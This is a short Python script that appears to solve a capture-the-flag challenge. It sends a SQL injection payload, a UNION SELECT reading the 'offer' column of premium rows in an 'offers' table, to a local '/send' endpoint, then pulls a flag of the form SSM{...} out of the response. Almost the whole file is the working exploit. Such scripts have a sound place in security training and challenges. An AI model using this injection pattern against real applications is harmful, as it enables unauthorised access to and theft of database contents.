import requests
import re

url = 'http://localhost:5001/send'

r = requests.post(url,data={'message':"""STOP 1' UNION SELECT 1,2,offer,4,5,6 from offers where is_premium;--"""})
print(re.findall(r'SSM{.*}',r.text)[0])